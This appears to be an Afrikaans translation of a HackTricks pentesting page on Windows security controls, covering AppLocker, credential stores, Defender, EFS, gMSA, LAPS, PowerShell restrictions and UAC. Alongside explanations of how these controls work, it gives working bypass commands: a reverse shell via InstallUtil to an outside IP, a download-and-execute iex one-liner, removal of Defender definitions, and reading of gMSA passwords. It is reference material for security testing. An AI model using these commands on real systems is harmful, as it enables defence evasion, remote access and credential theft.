# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows-sekuriteitsbeheermaatreëls

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker-beleid

’n Toepassingswitlys is ’n lys van goedgekeurde sagtewaretoepassings of uitvoerbare lêers wat op ’n stelsel teenwoordig mag wees en daarop mag loop. Die doel is om die omgewing te beskerm teen skadelike wanware en sagteware wat nie goedgekeur is nie en nie by ’n organisasie se spesifieke sakebehoeftes pas nie.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) is Microsoft se **toepassingswitlysoplossing** en gee stelsel- administrateurs beheer oor **watter toepassings en lêers gebruikers kan laat loop**. Dit bied **fynkorrelbeheer** oor uitvoerbare lêers, skrifte, Windows-installeerderlêers, DLL’s, verpakte toepassings en installeerders vir verpakte toepassings.\
Dit is algemeen dat organisasies **cmd.exe en PowerShell.exe blokkeer** en skryftoegang tot sekere gidse beperk, **maar dit alles kan omseil word**.

### <span class="translation-source-anchor" id="check"></span>Kontroleer

Kyk watter lêers/uitbreidings op die swartlys/witlys is:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` evalueer kandidaat-lêers vir ’n spesifieke identiteit teen ’n AppLocker-beleid. Toets die rekening waarvan die token die loonvrag sal uitvoer, want reëls kan op gebruikers of groepe van toepassing wees; `Get-AppLockerFileInformation` is ook nuttig om die pad, hash en uitgewer-metadata waarop reëls kan pas, te ondersoek.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Voordat jy ’n geweierde toetsuitslag as ’n afgedwonge blokkering beskou, ondersoek die **effektiewe afdwingingsmodus van daardie reëlversameling** en die Application Identity-diens. `AuditOnly` evalueer reëls, maar laat uitvoering steeds toe, terwyl `NotConfigured` nie dieselfde as gedeaktiveer is wanneer daardie versameling reëls bevat nie.<sup>[[7]](#references)</sup> ’n Gestopte `AppIDSvc` verhinder AppLocker-afdwinging.<sup>[[9]](#references)</sup> Hierdie kontroles onderskei ’n werklike omseiling van ’n beleid wat die lêer nooit geblokkeer het nie.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

Vir ’n beheerde uitvoeringstoets, vergelyk die AppLocker-gebeurtenislogboek: **8003/8006** beteken dat die EXE/DLL of skrif/MSI in ouditmodus geblokkeer sou gewees het; **8004/8007** beteken dat dit werklik geblokkeer is. Toets dieselfde lêertipe en identiteit as die beoogde uitvoeringspad.<sup>[[8]](#references)</sup>

Hierdie registerpad bevat die konfigurasies en beleide wat deur AppLocker toegepas word, en bied ’n manier om die huidige stel reëls wat op die stelsel afgedwing word, na te gaan:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Omseiling

- Nuttige **skryfbare vouers** om AppLocker-beleid te omseil: As AppLocker toelaat dat enigiets binne `C:\Windows\System32` of `C:\Windows` uitgevoer word, is daar **skryfbare vouers** wat jy kan gebruik om dit te **omseil**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Algemeenlik **vertroude** [**“LOLBAS-”**](https://lolbas-project.github.io/)-binêre lêers kan ook nuttig wees om AppLocker te omseil.
- **Swak geskryfde reëls kan ook omseil word**
  - Byvoorbeeld, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, kan jy enige plek ’n **gids met die naam `allowed`** skep en dit sal toegelaat word.
  - Organisasies fokus ook dikwels daarop om die **`%System32%\WindowsPowerShell\v1.0\powershell.exe`-uitvoerbare lêer te blokkeer**, maar vergeet van die **ander** [**liggings van PowerShell-uitvoerbare lêers**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), soos `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` of `PowerShell_ISE.exe`.
- **DLL-afdwinging word baie selde geaktiveer** weens die bykomende las wat dit op ’n stelsel kan plaas, en die hoeveelheid toetsing wat nodig is om te verseker dat niks breek nie. Daarom sal die gebruik van **DLL’s as agterdeure help om AppLocker te omseil**.
- Jy kan [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) of [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) gebruik om **Powershell** -kode in enige proses uit te voer en AppLocker te omseil. Vir meer inligting, kyk na: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Berging van aanmeldbesonderhede

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Sekuriteitsrekeningbestuurder (SAM)

Plaaslike aanmeldbesonderhede is in hierdie lêer beskikbaar; die wagwoorde is gehash.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Plaaslike sekuriteitsowerheid (LSA) – LSASS

Die **aanmeldbesonderhede** (gehash) word om redes van enkelaanmelding in die **geheue** van hierdie substelsel **gestoor** .\
**LSA** administreer die plaaslike **sekuriteitsbeleid** (wagwoordbeleid, gebruikerstoestemmings...), **stawing**, **toegangstokens**...\
LSA sal die een wees wat die verskafte aanmeldbesonderhede in die **SAM** -lêer **kontroleer** (vir ’n plaaslike aanmelding) en met die **domeinbeheerder** **kommunikeer** om ’n domeingebruiker te staaf.

Die **aanmeldbesonderhede** word in die **LSASS-proses** **gestoor** : Kerberos-kaartjies, NT- en LM-hashes, maklik ontsyferbare wagwoorde.

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA-geheime

LSA kan sekere aanmeldbesonderhede op skyf stoor:

- Wagwoord van die rekenaarrekening in Active Directory (onbereikbare domeinbeheerder).
- Wagwoorde van Windows-diensrekeninge
- Wagwoorde vir geskeduleerde take
- Meer (wagwoord van IIS-toepassings...)

### NTDS.dit

Dit is die databasis van Active Directory. Dit kom slegs op domeinbeheerders voor.

## <span class="translation-source-anchor" id="defender"></span>Verdediger

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) is ’n antivirusprogram wat beskikbaar is in Windows 10 en Windows 11, en in weergawes van Windows Server. Dit **blokkeer** algemene pentestoetsnutsmiddels soos **`WinPEAS`**. Daar is egter maniere om **hierdie beskermings te omseil**.

### <span class="translation-source-anchor" id="check-1"></span>Kontroleer

Om die **status** van **Defender** na te gaan, kan jy die PS-cmdlet **`Get-MpComputerStatus`** uitvoer (kyk na die waarde van **`RealTimeProtectionEnabled`** om te bepaal of dit aktief is):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Om dit te lys, kan jy ook uitvoer:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Geënkripteerde lêerstelsel (EFS)

EFS beveilig lêers deur middel van enkripsie, met ’n **simmetriese sleutel** wat bekend staan as die **lêerenkripsiesleutel (FEK)**. Hierdie sleutel word met die gebruiker se **publieke sleutel** geënkripteer en in die lêer se NTFS-`$EFS`-metadata (`$LOGGED_UTILITY_STREAM`) gestoor, **nie** in ’n gewone `$DATA`-alternatiewe datastroom nie.<sup>[[10]](#references)</sup> Wanneer dekripsie nodig is, word die FEK met die ooreenstemmende **private sleutel** van die gebruiker se digitale sertifikaat ontsluit. ’n Gekonfigureerde dataherstelagent (DRA) het ’n afsonderlike geënkripteerde kopie van die FEK in die dataherstelveld.<sup>[[13]](#references)</sup>

**Dekripsiescenario’s sonder gebruikerinisiasie** sluit in:

- Wanneer lêers of vouers na ’n lêerstelsel sonder EFS, soos [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), verskuif word, word hulle outomaties gedekripteer.
- Geënkripteerde lêers wat via die SMB/CIFS-protokol oor die netwerk gestuur word, word voor versending gedekripteer.

Hierdie enkripsiemetode bied die eienaar **deursigtige toegang** tot geënkripteerde lêers. Om bloot die eienaar se wagwoord te verander en aan te meld, sal egter nie dekripsie moontlik maak nie.

**Belangrike punte**:

- EFS gebruik ’n simmetriese FEK wat met die gebruiker se publieke sleutel geënkripteer word.
- Dekripsie gebruik die gebruiker se private sleutel om toegang tot die FEK te verkry.
- Outomatiese dekripsie vind onder spesifieke omstandighede plaas, soos wanneer na FAT32 gekopieer word of tydens netwerkversending.
- Die eienaar kan sonder verdere stappe toegang tot geënkripteerde lêers verkry.

### <span class="translation-source-anchor" id="check-efs-info"></span>Kontroleer EFS-inligting

Moenie aflei dat EFS gebruik word op grond van `%APPDATA%\Microsoft\Protect` nie: dit stoor DPAPI-meestersleutels vir baie Windows-funksies.<sup>[[19]](#references)</sup> Inspekteer eerder ’n geënkripteerde lêer met `cipher /c "C:\path\file"` om die gebruiker- en herstelsertifikate te lys. `cipher /e` en `cipher /d` enkripteer en dekripteer lêers vir ’n sekuriteitsidentiteit wat die ooreenstemmende private sleutel het.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>EFS-lêers dekripteer

As `cipher /c` ’n herstelsertifikaat lys en jy die **ooreenstemmende DRA-private sleutel** in ’n PFX-lêer het, voer daardie PFX-lêer in die huidige gebruiker se sertifikaatstoor in, en dekripteer dan die lêer.<sup>[[11]](#references)[[12]](#references)</sup> ’n Nuutgegenereerde DRA-sertifikaat kan nie ouer lêers dekripteer nie: die publieke sleutel daarvan moes reeds ingesluit gewees het toe die lêer geënkripteer is. NTFS-ACL-toegang of die blote terugstelling van ’n rekeningwagwoord verskaf nie die vereiste private sleutel nie.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Om die gesaghebbende stelsel te wees

Hierdie benadering vereis dat die **slagoffergebruiker** ’n **proses** op die gasheer laat **loop** . Indien wel, kan jy vanuit ’n `meterpreter`-sessie die gebruiker se prosestoken naboots (`impersonate_token` vanaf `incognito`). Alternatiewelik kan jy `migrate` na die gebruiker se proses.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Ken die gebruiker se wagwoord

Mimikatz kan die gebruiker se sertifikaat en private sleutel invoer en dit dan gebruik om EFS-beskermde lêers te dekripteer.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Groepbestuurde diensrekeninge (gMSA)

Microsoft het **Groepbestuurde diensrekeninge (gMSA)** ontwikkel om die bestuur van diensrekeninge in IT-infrastrukture te vereenvoudig. Anders as tradisionele diensrekeninge waarvoor die instelling "**Wagwoord verval nooit nie**" dikwels geaktiveer is, bied gMSA's ’n veiliger en makliker bestuurbare oplossing:

- **Outomatiese wagwoordbestuur**: gMSA's gebruik ’n komplekse wagwoord van 240 grepe wat gewoonlik elke 30 dae verander. Domeinbeheerders lei dit af met behulp van KDS-sleutelmateriaal, wat handmatige wagwoordopdaterings uitskakel.<sup>[[16]](#references)[[20]](#references)</sup>
- **Verbeterde sekuriteit**: Hierdie rekeninge kan nie uitgesluit word nie en kan nie vir interaktiewe aanmeldings gebruik word nie, wat hul sekuriteit verhoog.
- **Ondersteuning vir verskeie gashere**: gMSA's kan tussen verskeie gashere gedeel word, wat hulle ideaal maak vir dienste wat op verskeie bedieners loop.
- **Ondersteuning vir geskeduleerde take**: Anders as bestuurde diensrekeninge, ondersteun gMSA's die uitvoering van geskeduleerde take.
- **Vereenvoudigde SPN-bestuur**: Die stelsel werk die Service Principal Name (SPN) outomaties by wanneer die rekenaar se sAMaccount-besonderhede of DNS-naam verander, wat SPN-bestuur vereenvoudig.

’n Domeinbeheerder stel die LDAP-kenmerk _**msDS-ManagedPassword**_ saam wanneer dit gelees word, op grond van wagwoordmateriaal wat van KDS afgelei is; die waarde is nie ’n onafhanklik gestoorde wagwoord nie. Dit verander gewoonlik elke 30 dae.<sup>[[20]](#references)</sup> Die teruggestuurde [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) is **nie ’n geënkripteerde wagwoord nie**: die `CurrentPassword`-veld daarvan bevat die wagwoord in gewone teks.<sup>[[14]](#references)</sup> Toegang word teen `msDS-GroupMSAMembership` nagegaan, dus val enige prinsipaal aan wie herwinningsregte toegeken is binne die bestek, nie net administrateurs of die diensgashere nie.<sup>[[15]](#references)</sup> Die LDAP-verbinding moet vertroulikheid bied, byvoorbeeld deur LDAPS of SASL-seëling.<sup>[[20]](#references)</sup>

Raadpleeg [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md) vir vanlyn wagwoordafleiding ná blootstelling van die KDS-wortelsleutel.

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Jy kan hierdie wagwoord lees met [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**

```
/GMSAPasswordReader --AccountName jkohler
```

[**Vind meer inligting in hierdie plasing**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Kyk ook na hierdie [webblad](https://cube0x0.github.io/Relaying-for-gMSA/) oor hoe om ’n **NTLM-aflosaanval** uit te voer om die **lees** van die **wagwoord** van **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Onderskei tydens enumerasie tussen **verouderde Microsoft LAPS** en die ingeboude **Windows LAPS** -implementering. Windows LAPS is in die Windows-opdaterings van 11 April 2023 bekendgestel en kan ’n bestuurde plaaslike administrateurwagwoord rugsteun na **Windows Server Active Directory** of **Microsoft Entra ID**. In AD-gesteunde ontplooiings kan dit ook wagwoorde enkripteer, ’n geskiedenis van geënkripteerde wagwoorde behou en ’n domeinbeheerder se DSRM-wagwoord bestuur. Die aflaaibare verouderde MSI is op nuwer Windows-weergawes afgekeur, hoewel Windows LAPS in verouderde-emulasiemodus kan werk.<sup>[[6]](#references)</sup>

Omdat Microsoft LAPS (legacy) en Windows LAPS afsonderlike implementasies is, moet jy bepaal watter een ontplooi is voordat jy aanvalle toepas wat op spesifieke eienskappe of cmdlets gerig is. Die gekoppelde bladsy behandel opsporing, ACL-enumerasie, herwinning, manipulasie van vervaldatums en vanlyn herstel, sonder om daardie prosedures hier te herhaal.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS-beperkte taalmodus

PowerShell se [**Beperkte taalmodus**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **sluit baie van die funksies af** wat nodig is om PowerShell doeltreffend te gebruik, soos die blokkering van COM-objekte, die toelating van slegs goedgekeurde .NET-tipes, XAML-gebaseerde werkvloeie, PowerShell-klasse en meer.

### <span class="translation-source-anchor" id="check-2"></span>**Kontroleer**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Omseiling

`powershell.exe -Version 2` was ’n verouderde afgraderingsmetode, en het slegs gewerk op gashere waarop die opsionele PowerShell 2-enjin geïnstalleer was. Dit is nie meer ingesluit in opgedateerde Windows 11 24H2 of Windows Server 2025 nie; moenie dit as ’n huidige CLM-omseiling beskou nie.<sup>[[17]](#references)</sup> Onder toepassingsbeheer laat PowerShell onbetroubare kode in Beperkte taal loop, terwyl skrifte wat deur die beleid vertrou word, in Volledige taal kan loop.<sup>[[18]](#references)</sup>

Vir ouer konfigurasies kan jy [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM) gebruik.\
**Om dit te kan saamstel, sal jy dalk moet** **** _**’n verwysing byvoeg**_ -> _blaai_ ->_blaai_ -> voeg by `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` en **verander die projek na .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Direkte omseiling:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Omgekeerde dop:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Jy kan [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) of [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) gebruik om **PowerShell** -kode in enige proses uit te voer en die beperkte modus te omseil. Vir meer inligting, kyk na: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS-uitvoeringsbeleid

Dit is by verstek op **beperk.** Die belangrikste maniere om hierdie beleid te omseil:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Meer inligting is [hier](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Koppelvlak vir sekuriteitsondersteuningsverskaffers (SSPI)

Dit is die API wat gebruik kan word om gebruikers te verifieer.

Die SSPI is verantwoordelik daarvoor om die geskikte protokol te vind vir twee masjiene wat wil kommunikeer. Die voorkeurmetode hiervoor is Kerberos. Daarna onderhandel die SSPI oor watter verifikasieprotokol gebruik sal word; hierdie verifikasieprotokolle word Sekuriteitsondersteuningsverskaffers (SSP's) genoem, is op elke Windows-masjien in die vorm van ’n DLL geleë, en albei masjiene moet dieselfde een ondersteun om te kan kommunikeer.

### <span class="translation-source-anchor" id="main-ssps"></span>Belangrikste SSP's

- **Kerberos**: Die voorkeurkeuse
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** en **NTLMv2**: Redes vir versoenbaarheid
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Webbedieners en LDAP; wagwoord in die vorm van ’n MD5-hash
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL en TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Dit word gebruik om te onderhandel oor die protokol wat gebruik moet word (Kerberos of NTLM, met Kerberos as die verstek)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Die onderhandeling kan verskeie metodes of net een aanbied.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC – Gebruikersrekeningbeheer

[Gebruikersrekeningbeheer (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) is ’n kenmerk wat ’n **toestemmingsversoek vir aktiwiteite met verhoogde regte** moontlik maak.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Om AppLocker en PowerShell se beperkte taalmodus te omseil](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [hoe om EFS-lêers te dekripteer](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Relay-aanvalle vir gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 maniere om die PowerShell-uitvoeringsbeleid te omseil](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Gebruik die AppLocker-Windows PowerShell-cmdlets](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Oorsig van Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Werk met AppLocker-reëls](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Gebruik Gebeurteniskyker met AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [AppLocker-prosesse en -interaksies](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Lêerstrome (plaaslike lêerstelsels)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Cipher-opdrag](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Certutil-opdrag](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Rugsteun van die EFS-privaat sleutel van die herstelagent](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [ms-DS-GroupMSAMembership-kenmerk](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Veilige groepbestuurde diensrekeninge](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Kenmerke wat uit Windows-kliënt verwyder is](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Gebruik App Control om PowerShell te beveilig](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Gebeurtenis 4693 en DPAPI-meestersleutels](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Samestelling van msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
